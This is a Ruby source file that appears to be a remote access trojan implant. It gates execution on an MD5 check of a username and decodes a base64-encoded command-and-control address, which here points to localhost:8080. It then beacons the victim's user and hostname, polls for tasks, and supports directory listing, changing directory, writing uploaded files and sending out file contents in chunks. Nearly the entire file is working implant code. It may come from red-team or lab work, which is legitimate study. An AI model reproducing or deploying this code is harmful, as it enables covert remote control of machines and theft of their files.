require 'digest'
require 'base64'
require 'uri'
require 'net/http'
def envkey()
  user = 'target_user'
  md5 = Digest::MD5.new
  md5.update user
  if md5.hexdigest == '61939095303cdd97c2a71db196a78a21'
    return Base64.decode64("aHR0cDovL2xvY2FsaG9zdDo4MDgw")
  else
    exit
  end
end
class Crypto
  def enc(data)
    Base64.encode64(data)
  end
  def dec(data)
    Base64.decode64(data)
  end
end
class Channel
  require 'socket'
  def initialize()
    @server = envkey()
    @crypto = Crypto.new
    imp_id = 'file1'
    user = ENV["USER"]
    comp = Socket.gethostname
    dom = Socket.gethostname
    rand = (0...5).map{(97+ rand(26)).chr}.join
    @rat_id = Base64.encode64("#{rand}:#{imp_id}:#{user}:#{comp}:#{dom}")
  end
  def get_task()
    get_task = URI("#{@server}/?id=#{@rat_id}")
    enc_task = Net::HTTP.get_response(get_task)
    @crypto.dec(enc_task.body)
  end
  def task_io(data)
    enc_output = @crypto.enc(data)
    post_output = URI("#{@server}/")
    post_response = Net::HTTP.post(post_output, enc_output)
    post_response.body
  end
end
$pwd = `pwd`

@interval = 5
@channel = Channel.new()
while true
  task = @channel.get_task()
  if (task != '') then
    task_id = verb = task.split(':')[0]
    verb = task.split(':')[1]
    if(verb == 'wd') then
      @channel.task_io("#{task_id}:#{Base64.encode64($pwd)}")
    elsif(verb == 'cd') then
      path = Base64.decode64(task.split(':')[2])
      $pwd = path
      @channel.task_io("#{task_id}:#{Base64.encode64($pwd)}")
    elsif(verb == 'ls') then
      path = task.split(':')[2]
      output = `ls -al "#{Base64.decode64(path)}"`.strip!
      @channel.task_io("#{task_id}:#{Base64.encode64(output)}")
    elsif(verb == 'up') then
      path = Base64.decode64(task.split(':')[2])
      $new_file = File.new(path,'w')
      loop do
        chunk = @channel.task_io("#{task_id}:#{''}")
        if chunk == '' then
          $new_file.close
          break
        end
        $new_file << Base64.decode64(chunk)
      end
      $new_file.close()
    elsif(verb == 'dl') then
      path = Base64.decode64(task.split(':')[2])
      File.open(path).each(nil, 1024) do |chunk|
        @channel.task_io("#{task_id}:#{Base64.encode64(chunk)}")
      end
      @channel.task_io("#{task_id}:")
    end
  end
  sleep @interval
end
